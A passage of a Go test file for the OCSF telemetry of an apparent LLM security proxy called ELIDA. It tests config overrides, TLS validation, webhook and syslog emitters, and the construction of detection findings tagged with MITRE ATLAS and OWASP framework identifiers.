	if cfg.OCSF.Syslog.Tag != "elida" {
		t.Errorf("expected syslog tag elida, got %s", cfg.OCSF.Syslog.Tag)
	}
}

func TestOCSFEnvOverrides(t *testing.T) {
	t.Setenv("ELIDA_OCSF_ENABLED", "true")
	t.Setenv("ELIDA_OCSF_STDOUT_ENABLED", "true")
	t.Setenv("ELIDA_OCSF_WEBHOOK_ENABLED", "true")
	t.Setenv("ELIDA_OCSF_WEBHOOK_URL", "https://siem.test/ocsf")
	t.Setenv("ELIDA_OCSF_SYSLOG_ENABLED", "true")
	t.Setenv("ELIDA_OCSF_SYSLOG_ADDR", "syslog.test:514")
	t.Setenv("ELIDA_OCSF_SYSLOG_PROTOCOL", "tcp")

	cfg, err := config.Load("../../configs/elida.yaml")
	if err != nil {
		t.Fatal(err)
	}
	if !cfg.OCSF.Enabled {
		t.Error("expected OCSF enabled via env")
	}
	if !cfg.OCSF.Stdout.Enabled {
		t.Error("expected stdout enabled via env")
	}
	if !cfg.OCSF.Webhook.Enabled {
		t.Error("expected webhook enabled via env")
	}
	if cfg.OCSF.Webhook.URL != "https://siem.test/ocsf" {
		t.Errorf("expected webhook URL from env, got %s", cfg.OCSF.Webhook.URL)
	}
	if !cfg.OCSF.Syslog.Enabled {
		t.Error("expected syslog enabled via env")
	}
	if cfg.OCSF.Syslog.Addr != "syslog.test:514" {
		t.Errorf("expected syslog addr from env, got %s", cfg.OCSF.Syslog.Addr)
	}
	if cfg.OCSF.Syslog.Protocol != "tcp" {
		t.Errorf("expected syslog protocol tcp from env, got %s", cfg.OCSF.Syslog.Protocol)
	}
}

func TestOCSFTLSEnvOverrides(t *testing.T) {
	caPath, certPath, keyPath := generateTestCert(t)

	t.Setenv("ELIDA_OCSF_WEBHOOK_CA_FILE", caPath)
	t.Setenv("ELIDA_OCSF_WEBHOOK_CERT_FILE", certPath)
	t.Setenv("ELIDA_OCSF_WEBHOOK_KEY_FILE", keyPath)
	t.Setenv("ELIDA_OCSF_WEBHOOK_INSECURE", "true")
	t.Setenv("ELIDA_OCSF_SYSLOG_CA_FILE", caPath)
	t.Setenv("ELIDA_OCSF_SYSLOG_CERT_FILE", certPath)
	t.Setenv("ELIDA_OCSF_SYSLOG_KEY_FILE", keyPath)
	t.Setenv("ELIDA_OCSF_SYSLOG_INSECURE", "true")

	cfg, err := config.Load("../../configs/elida.yaml")
	if err != nil {
		t.Fatal(err)
	}
	// Webhook TLS
	if cfg.OCSF.Webhook.TLS.CAFile != caPath {
		t.Errorf("webhook CA file: got %s", cfg.OCSF.Webhook.TLS.CAFile)
	}
	if cfg.OCSF.Webhook.TLS.CertFile != certPath {
		t.Errorf("webhook cert file: got %s", cfg.OCSF.Webhook.TLS.CertFile)
	}
	if cfg.OCSF.Webhook.TLS.KeyFile != keyPath {
		t.Errorf("webhook key file: got %s", cfg.OCSF.Webhook.TLS.KeyFile)
	}
	if !cfg.OCSF.Webhook.TLS.InsecureSkipVerify {
		t.Error("expected webhook insecure_skip_verify true")
	}
	// Syslog TLS
	if cfg.OCSF.Syslog.TLS.CAFile != caPath {
		t.Errorf("syslog CA file: got %s", cfg.OCSF.Syslog.TLS.CAFile)
	}
	if cfg.OCSF.Syslog.TLS.CertFile != certPath {
		t.Errorf("syslog cert file: got %s", cfg.OCSF.Syslog.TLS.CertFile)
	}
	if cfg.OCSF.Syslog.TLS.KeyFile != keyPath {
		t.Errorf("syslog key file: got %s", cfg.OCSF.Syslog.TLS.KeyFile)
	}
	if !cfg.OCSF.Syslog.TLS.InsecureSkipVerify {
		t.Error("expected syslog insecure_skip_verify true")
	}
}

func TestOCSFValidation_WebhookHTTPRejected(t *testing.T) {
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Webhook.Enabled = true
	cfg.OCSF.Webhook.URL = "http://plain.example.com"
	result := cfg.Validate()
	if result.Valid {
		t.Error("expected validation failure for plain HTTP webhook")
	}
	found := false
	for _, e := range result.Errors {
		if e.Field == "ocsf.webhook.url" {
			found = true
		}
	}
	if !found {
		t.Error("expected validation error on ocsf.webhook.url field")
	}
}

func TestOCSFValidation_WebhookHTTPAllowedWithInsecure(t *testing.T) {
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Webhook.Enabled = true
	cfg.OCSF.Webhook.URL = "http://plain.example.com"
	cfg.OCSF.Webhook.TLS.InsecureSkipVerify = true
	result := cfg.Validate()
	for _, e := range result.Errors {
		if e.Field == "ocsf.webhook.url" {
			t.Errorf("unexpected validation error: %s", e.Message)
		}
	}
}

func TestOCSFValidation_WebhookInvalidURL(t *testing.T) {
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Webhook.Enabled = true
	cfg.OCSF.Webhook.URL = "://bad"
	result := cfg.Validate()
	found := false
	for _, e := range result.Errors {
		if e.Field == "ocsf.webhook.url" {
			found = true
		}
	}
	if !found {
		t.Error("expected validation error for invalid URL")
	}
}

func TestOCSFValidation_CertWithoutKey(t *testing.T) {
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Webhook.TLS.CertFile = "/some/cert.pem"
	// KeyFile intentionally empty
	result := cfg.Validate()
	found := false
	for _, e := range result.Errors {
		if e.Field == "ocsf.webhook.tls" {
			found = true
		}
	}
	if !found {
		t.Error("expected validation error for cert without key")
	}
}

func TestOCSFValidation_KeyWithoutCert(t *testing.T) {
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Syslog.TLS.KeyFile = "/some/key.pem"
	// CertFile intentionally empty
	result := cfg.Validate()
	found := false
	for _, e := range result.Errors {
		if e.Field == "ocsf.syslog.tls" {
			found = true
		}
	}
	if !found {
		t.Error("expected validation error for key without cert")
	}
}

func TestOCSFValidation_CAFileNotFound(t *testing.T) {
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Webhook.TLS.CAFile = "/nonexistent/ca.pem"
	result := cfg.Validate()
	found := false
	for _, e := range result.Errors {
		if e.Field == "ocsf.webhook.tls.ca_file" {
			found = true
		}
	}
	if !found {
		t.Error("expected validation error for missing CA file")
	}
}

func TestOCSFValidation_SyslogCAFileNotFound(t *testing.T) {
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Syslog.TLS.CAFile = "/nonexistent/ca.pem"
	result := cfg.Validate()
	found := false
	for _, e := range result.Errors {
		if e.Field == "ocsf.syslog.tls.ca_file" {
			found = true
		}
	}
	if !found {
		t.Error("expected validation error for missing syslog CA file")
	}
}

func TestOCSFValidation_ValidCertKeyPair(t *testing.T) {
	_, certPath, keyPath := generateTestCert(t)
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Webhook.TLS.CertFile = certPath
	cfg.OCSF.Webhook.TLS.KeyFile = keyPath
	result := cfg.Validate()
	for _, e := range result.Errors {
		if strings.Contains(e.Field, "ocsf.webhook.tls") {
			t.Errorf("unexpected TLS validation error: %s: %s", e.Field, e.Message)
		}
	}
}

func TestOCSFValidation_ValidCAFile(t *testing.T) {
	caPath, _, _ := generateTestCert(t)
	cfg, _ := config.Load("nonexistent.yaml")
	cfg.OCSF.Webhook.TLS.CAFile = caPath
	result := cfg.Validate()
	for _, e := range result.Errors {
		if e.Field == "ocsf.webhook.tls.ca_file" {
			t.Errorf("unexpected CA file validation error: %s", e.Message)
		}
	}
}

// --- Emitter error path tests ---

func TestWebhookEmptyURL(t *testing.T) {
	_, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Webhook: config.OCSFWebhookConfig{Enabled: true, URL: ""},
	})
	if err == nil {
		t.Fatal("expected error for empty webhook URL")
	}
}

func TestWebhookInvalidURL(t *testing.T) {
	_, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Webhook: config.OCSFWebhookConfig{Enabled: true, URL: "://bad"},
	})
	if err == nil {
		t.Fatal("expected error for invalid webhook URL")
	}
}

func TestWebhookServerError(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusInternalServerError)
	}))
	defer srv.Close()

	emitter, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Webhook: config.OCSFWebhookConfig{
			Enabled:    true,
			URL:        srv.URL,
			RetryCount: 0,
			TLS:        config.OCSFTLSConfig{InsecureSkipVerify: true},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer emitter.Close()

	nozzle := emitter.Nozzles()[0]
	err = nozzle.Emit(context.Background(), []byte(`{"test":true}`))
	if err == nil {
		t.Fatal("expected error for 500 response")
	}
	if !strings.Contains(err.Error(), "500") {
		t.Errorf("expected error to mention 500, got: %s", err)
	}
}

func TestWebhookRetrySuccess(t *testing.T) {
	var mu sync.Mutex
	attempts := 0
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		attempts++
		a := attempts
		mu.Unlock()
		if a == 1 {
			w.WriteHeader(http.StatusServiceUnavailable)
			return
		}
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	emitter, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Webhook: config.OCSFWebhookConfig{
			Enabled:    true,
			URL:        srv.URL,
			RetryCount: 2,
			TLS:        config.OCSFTLSConfig{InsecureSkipVerify: true},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer emitter.Close()

	nozzle := emitter.Nozzles()[0]
	err = nozzle.Emit(context.Background(), []byte(`{"test":true}`))
	if err != nil {
		t.Fatalf("expected retry to succeed, got: %v", err)
	}
	mu.Lock()
	if attempts != 2 {
		t.Errorf("expected 2 attempts, got %d", attempts)
	}
	mu.Unlock()
}

func TestSyslogEmptyAddr(t *testing.T) {
	_, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Syslog:  config.OCSFSyslogConfig{Enabled: true, Addr: ""},
	})
	if err == nil {
		t.Fatal("expected error for empty syslog addr")
	}
}

func TestSyslogUDPNozzle(t *testing.T) {
	// Start a UDP listener
	pc, err := (&net.ListenConfig{}).ListenPacket(context.Background(), "udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer pc.Close()

	emitter, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Syslog: config.OCSFSyslogConfig{
			Enabled:  true,
			Addr:     pc.LocalAddr().String(),
			Protocol: "udp",
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer emitter.Close()

	finding := telemetry.BuildBlockDetection("sess-udp", "test", "bad", "openai", "gpt-4", nil)
	emitter.Emit(context.Background(), telemetry.OCSFClassDetectionFinding, finding.SeverityID, finding)

	buf := make([]byte, 8192)
	if err := pc.SetReadDeadline(time.Now().Add(2 * time.Second)); err != nil {
		t.Fatal(err)
	}
	n, _, readErr := pc.ReadFrom(buf)
	if readErr != nil {
		t.Fatalf("no UDP message received: %v", readErr)
	}
	msg := string(buf[:n])
	if !strings.Contains(msg, `"class_uid":2004`) {
		t.Errorf("UDP syslog missing OCSF payload: %s", msg)
	}
}

func TestSyslogTCPNozzle(t *testing.T) {
	ln, err := (&net.ListenConfig{}).Listen(context.Background(), "tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()

	received := make(chan string, 1)
	go func() {
		c, acceptErr := ln.Accept()
		if acceptErr != nil {
			return
		}
		defer c.Close() //nolint:errcheck
		scanner := bufio.NewScanner(c)
		if scanner.Scan() {
			received <- scanner.Text()
		}
	}()

	emitter, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Syslog: config.OCSFSyslogConfig{
			Enabled:  true,
			Addr:     ln.Addr().String(),
			Protocol: "tcp",
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer emitter.Close()

	finding := telemetry.BuildBlockDetection("sess-tcp", "test", "bad", "openai", "gpt-4", nil)
	emitter.Emit(context.Background(), telemetry.OCSFClassDetectionFinding, finding.SeverityID, finding)

	select {
	case msg := <-received:
		if !strings.Contains(msg, `"class_uid":2004`) {
			t.Errorf("TCP syslog missing OCSF payload: %s", msg)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for TCP syslog message")
	}
}

func TestSyslogDefaultProtocol(t *testing.T) {
	// Start a UDP listener — default protocol should be udp
	pc, err := (&net.ListenConfig{}).ListenPacket(context.Background(), "udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer pc.Close()

	emitter, err := telemetry.NewOCSFEmitter(config.OCSFConfig{
		Enabled: true,
		Syslog: config.OCSFSyslogConfig{
			Enabled:  true,
			Addr:     pc.LocalAddr().String(),
			Protocol: "", // empty → should default to udp
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer emitter.Close()

	finding := telemetry.BuildBlockDetection("sess-def", "test", "bad", "openai", "gpt-4", nil)
	emitter.Emit(context.Background(), telemetry.OCSFClassDetectionFinding, finding.SeverityID, finding)

	buf := make([]byte, 8192)
	if err := pc.SetReadDeadline(time.Now().Add(2 * time.Second)); err != nil {
		t.Fatal(err)
	}
	n, _, readErr := pc.ReadFrom(buf)
	if readErr != nil {
		t.Fatalf("no UDP message received with default protocol: %v", readErr)
	}
	if !strings.Contains(string(buf[:n]), `"class_uid":2004`) {
		t.Error("default protocol syslog missing OCSF payload")
	}
}

func TestBuildTLSConfigInvalidCAPEM(t *testing.T) {
	dir := t.TempDir()
	badCA := filepath.Join(dir, "bad-ca.pem")
	err := os.WriteFile(badCA, []byte("not a valid PEM"), 0600)
	if err != nil {
		t.Fatal(err)
	}
	_, err = telemetry.BuildTLSConfigForTest(config.OCSFTLSConfig{CAFile: badCA})
	if err == nil {
		t.Fatal("expected error for invalid CA PEM content")
	}
}

func TestBuildTLSConfigBadCertKeyPair(t *testing.T) {
	dir := t.TempDir()
	// Write a valid-looking PEM cert but mismatched key
	certPath := filepath.Join(dir, "cert.pem")
	keyPath := filepath.Join(dir, "key.pem")
	err := os.WriteFile(certPath, []byte("-----BEGIN CERTIFICATE-----\naGVsbG8=\n-----END CERTIFICATE-----\n"), 0600)
	if err != nil {
		t.Fatal(err)
	}
	err = os.WriteFile(keyPath, []byte("-----BEGIN EC PRIVATE KEY-----\naGVsbG8=\n-----END EC PRIVATE KEY-----\n"), 0600)
	if err != nil {
		t.Fatal(err)
	}
	_, err = telemetry.BuildTLSConfigForTest(config.OCSFTLSConfig{CertFile: certPath, KeyFile: keyPath})
	if err == nil {
		t.Fatal("expected error for bad cert/key pair")
	}
}

// --- OTEL OCSF wiring tests ---

func TestProviderSetOCSFEmitter(t *testing.T) {
	cfg := telemetry.Config{
		Enabled:     false,
		Exporter:    "none",
		ServiceName: "elida-test",
	}
	provider, err := telemetry.NewProvider(cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer provider.Shutdown(context.Background()) //nolint:errcheck

	nozzle := &mockNozzle{}
	emitter := telemetry.NewOCSFEmitterForTest([]telemetry.OCSFNozzle{nozzle})
	provider.SetOCSFEmitter(emitter)

	// EmitBlockLog should emit to OCSF even with telemetry disabled
	provider.EmitBlockLog(context.Background(), "sess-1", "test_rule", "bad text", "openai", "gpt-4", nil)

	events := nozzle.getEvents()
	if len(events) != 1 {
		t.Fatalf("expected 1 OCSF event from EmitBlockLog, got %d", len(events))
	}
	var parsed map[string]any
	if err := json.Unmarshal(events[0], &parsed); err != nil {
		t.Fatalf("invalid JSON from OCSF block detection: %v", err)
	}
	classUID, ok := parsed["class_uid"].(float64)
	if !ok || int(classUID) != 2004 {
		t.Errorf("unexpected class_uid: %v", parsed["class_uid"])
	}
}

func TestProviderExportSessionRecordWithOCSF(t *testing.T) {
	cfg := telemetry.Config{
		Enabled:     false,
		Exporter:    "none",
		ServiceName: "elida-test",
	}
	provider, err := telemetry.NewProvider(cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer provider.Shutdown(context.Background()) //nolint:errcheck

	nozzle := &mockNozzle{}
	emitter := telemetry.NewOCSFEmitterForTest([]telemetry.OCSFNozzle{nozzle})
	provider.SetOCSFEmitter(emitter)

	record := telemetry.SessionRecord{
		SessionID:    "sess-export",
		Backend:      "openai",
		Model:        "gpt-4",
		DurationMs:   1500,
		RequestCount: 3,
		TokensIn:     100,
		TokensOut:    200,
		Violations: []telemetry.Violation{
			{
				RuleName:      "prompt_injection",
				Description:   "Prompt injection detected",
				Severity:      "critical",
				Action:        "block",
				EventCategory: "prompt_injection",
				FrameworkRef:  "OWASP-LLM01",
			},
			{
				RuleName:    "data_exfil",
				Description: "Data exfiltration",
				Severity:    "warning",
				Action:      "flag",
			},
		},
	}

	provider.ExportSessionRecord(context.Background(), record)

	events := nozzle.getEvents()
	if len(events) != 2 {
		t.Fatalf("expected 2 OCSF events (one per violation), got %d", len(events))
	}

	// Verify first event
	var first map[string]any
	if err := json.Unmarshal(events[0], &first); err != nil {
		t.Fatal(err)
	}
	classUID, ok := first["class_uid"].(float64)
	if !ok || int(classUID) != 2004 {
		t.Errorf("event 0: unexpected class_uid: %v", first["class_uid"])
	}
}

func TestProviderExportSessionRecordNoOCSFNoTelemetry(t *testing.T) {
	cfg := telemetry.Config{
		Enabled:     false,
		Exporter:    "none",
		ServiceName: "elida-test",
	}
	provider, err := telemetry.NewProvider(cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer provider.Shutdown(context.Background()) //nolint:errcheck

	// No OCSF emitter set, telemetry disabled — should be a no-op (no panic)
	record := telemetry.SessionRecord{
		SessionID: "sess-noop",
		Violations: []telemetry.Violation{
			{RuleName: "test", Severity: "info"},
		},
	}
	provider.ExportSessionRecord(context.Background(), record)
}

func TestAnomalyAlertOmitsInvalidMeasurement(t *testing.T) {
	for _, category := range []string{"compound_anomaly", "rate_anomaly"} {
		for _, snapshot := range []*policy.AnomalyEvidence{nil, {Score: math.NaN()}, {Score: 0.5, RateScore: math.Inf(1)}, {ExpectedRequests: math.Inf(-1)}} {
			v := policy.Violation{RuleName: "burst", EventCategory: category, Action: "block",
				EventID: "evt-42", Timestamp: time.Now(), Anomaly: snapshot}
			f := telemetry.BuildAnomalyAlert("session", v)
			if _, err := telemetry.MarshalOCSFEvent(f); err != nil {
				t.Fatalf("%s: invalid measurement blocked the alert: %v", category, err)
			}
			u := f.Unmapped
			if u.EventID != v.EventID || u.Action != v.Action || f.Time != v.Timestamp.UnixMilli() ||
				u.Anomaly != nil || u.CompoundScore != 0 || u.RateScore != 0 || u.EntropyScore != 0 {
				t.Fatalf("%s: incomplete or misleading fallback: %+v", category, u)
			}
		}
	}
}

func TestBuildCompoundAnomalyDetection(t *testing.T) {
	finding := telemetry.BuildCompoundAnomalyDetection("sess-compound", 0.35, 0.7, 0.5, "compound_anomaly")

	if finding.ClassUID != 2004 {
		t.Errorf("expected class_uid 2004, got %d", finding.ClassUID)
	}
	if finding.Analytic.Name != "M3-CUSUM" {
		t.Errorf("expected analytic name M3-CUSUM, got %s", finding.Analytic.Name)
	}
	if finding.Actor.Session.UID != "sess-compound" {
		t.Errorf("expected session UID sess-compound, got %s", finding.Actor.Session.UID)
	}
	if len(finding.FindingInfo.Types) != 1 || finding.FindingInfo.Types[0] != "compound_anomaly" {
		t.Errorf("expected finding type compound_anomaly, got %v", finding.FindingInfo.Types)
	}
	if finding.Unmapped.CompoundScore != 0.35 {
		t.Errorf("expected compound_score 0.35, got %f", finding.Unmapped.CompoundScore)
	}
	if finding.Unmapped.RateScore != 0.7 {
		t.Errorf("expected rate_score 0.7, got %f", finding.Unmapped.RateScore)
	}
	if finding.Unmapped.EntropyScore != 0.5 {
		t.Errorf("expected entropy_score 0.5, got %f", finding.Unmapped.EntropyScore)
	}
}

func TestCompoundAnomalyDetectionSeverity(t *testing.T) {
	// Low score → info
	f := telemetry.BuildCompoundAnomalyDetection("s", 0.10, 0.5, 0.2, "test")
	if f.SeverityID != 1 {
		t.Errorf("score 0.10: expected severity 1 (info), got %d", f.SeverityID)
	}

	// Medium score → warning
	f = telemetry.BuildCompoundAnomalyDetection("s", 0.20, 0.6, 0.33, "test")
	if f.SeverityID != 3 {
		t.Errorf("score 0.20: expected severity 3 (warning), got %d", f.SeverityID)
	}

	// High score → critical
	f = telemetry.BuildCompoundAnomalyDetection("s", 0.60, 0.9, 0.67, "test")
	if f.SeverityID != 5 {
		t.Errorf("score 0.60: expected severity 5 (critical), got %d", f.SeverityID)
	}
}

// The tool-chain finding is the M3-lite finding's twin: same Detection
// Finding envelope and the same behavioral_anomaly type, with the Markov
// analytic and the perplexity/percentile numbers in the unmapped block.
func TestBuildToolChainAnomalyDetection(t *testing.T) {
	ref := telemetry.BuildAnomalyDetection("sess-tc", 5.5, "anomalous", "code_edit")
	df := telemetry.BuildToolChainAnomalyDetection("sess-tc", 0.97, 12.5, "global", "code_edit")

	if df.ClassUID != ref.ClassUID || df.CategoryUID != ref.CategoryUID || df.TypeUID != ref.TypeUID || df.ActivityID != ref.ActivityID {
		t.Fatalf("envelope = %d/%d/%d/%d, want the M3-lite finding's %d/%d/%d/%d",
			df.ClassUID, df.CategoryUID, df.TypeUID, df.ActivityID, ref.ClassUID, ref.CategoryUID, ref.TypeUID, ref.ActivityID)
	}
	if len(df.FindingInfo.Types) != 1 || df.FindingInfo.Types[0] != "behavioral_anomaly" {
		t.Fatalf("finding types = %v, want [behavioral_anomaly]", df.FindingInfo.Types)
	}
	if df.FindingInfo.Title != "code_edit" {
		t.Fatalf("finding title = %q, want the session class", df.FindingInfo.Title)
	}
	if df.Analytic.Name != "tool-chain Markov" {
		t.Fatalf("analytic name = %q, want \"tool-chain Markov\"", df.Analytic.Name)
	}
	if df.Analytic.Type != ref.Analytic.Type {
		t.Fatalf("analytic type = %q, want the M3-lite finding's %q", df.Analytic.Type, ref.Analytic.Type)
	}
	if df.Actor.Session.UID != "sess-tc" {
		t.Fatalf("actor session = %q, want sess-tc", df.Actor.Session.UID)
	}
	if df.AIModel != nil || df.MessageContext != nil {
		t.Fatalf("no ai_operation overlay belongs on an anomaly finding: %+v %+v", df.AIModel, df.MessageContext)
	}
	tc := df.Unmapped.ToolChain
	if tc == nil {
		t.Fatal("unmapped.elida.tool_chain not populated")
	}
	if tc.Percentile != 0.97 || tc.Perplexity != 12.5 || tc.ClassUsed != "global" {
		t.Fatalf("tool_chain = %+v, want percentile 0.97 / perplexity 12.5 / class_used global", *tc)
	}

	data, err := telemetry.MarshalOCSFEvent(df)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	var m map[string]any
	if err := json.Unmarshal(data, &m); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	un, ok := m["unmapped"].(map[string]any)
	if !ok {
		t.Fatalf("no unmapped block: %s", data)
	}
	block, ok := un["elida.tool_chain"].(map[string]any)
	if !ok {
		t.Fatalf("JSON lost elida.tool_chain: %s", data)
	}
	for k, want := range map[string]float64{"percentile": 0.97, "perplexity": 12.5} {
		if got, ok := block[k].(float64); !ok || got != want {
			t.Fatalf("elida.tool_chain.%s = %v, want %v", k, block[k], want)
		}
	}
	if block["class_used"] != "global" {
		t.Fatalf("elida.tool_chain.class_used = %v, want global", block["class_used"])
	}
}

// The class names are operator-controlled (config and artifact), but the
// finding sanitizes them anyway: free text never reaches a nozzle.
func TestBuildToolChainAnomalyDetectionSanitizesClassNames(t *testing.T) {
	const sentinel = `leak "me" now`
	df := telemetry.BuildToolChainAnomalyDetection("s", 0.5, 1.0, sentinel, sentinel)
	data, err := telemetry.MarshalOCSFEvent(df)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	if strings.Contains(string(data), "leak") {
		t.Fatalf("free-text class names reached the finding: %s", data)
	}
	if df.FindingInfo.Title != "" || df.Unmapped.ToolChain.ClassUsed != "" {
		t.Fatalf("free text survived sanitization: title=%q class_used=%q", df.FindingInfo.Title, df.Unmapped.ToolChain.ClassUsed)
	}
	// An identifier-shaped name passes through intact.
	ok := telemetry.BuildToolChainAnomalyDetection("s", 0.5, 1.0, "global", "code_edit")
	if ok.FindingInfo.Title != "code_edit" || ok.Unmapped.ToolChain.ClassUsed != "global" {
		t.Fatalf("identifier-shaped names must survive: %+v", ok.FindingInfo)
	}
}

func TestToolChainAnomalySeverityThresholds(t *testing.T) {
	for _, c := range []struct {
		percentile float64
		want       int
	}{
		{0.0, 1}, {0.74, 1}, {0.75, 3}, {0.94, 3}, {0.95, 5}, {1.0, 5},
	} {
		if got := telemetry.BuildToolChainAnomalyDetection("s", c.percentile, 1.0, "global", "c").SeverityID; got != c.want {
			t.Errorf("percentile %.2f: severity = %d, want %d", c.percentile, got, c.want)
		}
	}
}

func TestPolicyDetectionCarriesFrameworkTags(t *testing.T) {
	v := telemetry.Violation{RuleName: "r", Severity: "critical", FrameworkRef: "OWASP-LLM01",
		Frameworks: []string{"owasp-llm-2026:LLM01", "mitre-atlas:AML.T0051.000", "mitre-atlas:AML.T0054"}}
	f := telemetry.BuildPolicyDetection("s1", v, telemetry.SessionRecord{})
	if f.Analytic.UID != "OWASP-LLM01" {
		t.Errorf("analytic.uid = %q; must not change during the transition", f.Analytic.UID)
	}
	if !slices.Equal(f.Unmapped.Frameworks, v.Frameworks) {
		t.Errorf("elida.frameworks = %v", f.Unmapped.Frameworks)
	}
	want := []telemetry.OCSFAttack{
		{Technique: &telemetry.OCSFTechnique{UID: "AML.T0051", Name: "LLM Prompt Injection"},
			SubTechnique: &telemetry.OCSFTechnique{UID: "AML.T0051.000", Name: "Direct"}, Version: "2026.11"},
		{Technique: &telemetry.OCSFTechnique{UID: "AML.T0054", Name: "LLM Jailbreak"}, Version: "2026.11"},
	}
	if !reflect.DeepEqual(f.FindingInfo.Attacks, want) {
		t.Errorf("attacks = %+v", f.FindingInfo.Attacks)
	}
}

func TestDetectionWithoutATLASTagsHasNoAttacksKey(t *testing.T) {
	v := telemetry.Violation{RuleName: "r", Severity: "warning", Frameworks: []string{"owasp-llm-2026:LLM02"}}
	raw, err := json.Marshal(telemetry.BuildPolicyDetection("s1", v, telemetry.SessionRecord{}))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(raw), `"attacks"`) || !strings.Contains(string(raw), `"elida.frameworks":["owasp-llm-2026:LLM02"]`) {
		t.Fatalf("finding = %s", raw)
	}
}

func TestBlockDetectionCarriesFrameworkTags(t *testing.T) {
	f := telemetry.BuildBlockDetection("s1", "block_dangerous_tools", "x", "b", "m", []string{"mitre-atlas:AML.T0053"})
	want := []telemetry.OCSFAttack{{Technique: &telemetry.OCSFTechnique{UID: "AML.T0053", Name: "AI Agent Tool Invocation"}, Version: "2026.11"}}
	if !reflect.DeepEqual(f.FindingInfo.Attacks, want) || !slices.Equal(f.Unmapped.Frameworks, []string{"mitre-atlas:AML.T0053"}) {
		t.Fatalf("attacks = %+v, frameworks = %v", f.FindingInfo.Attacks, f.Unmapped.Frameworks)
	}
}
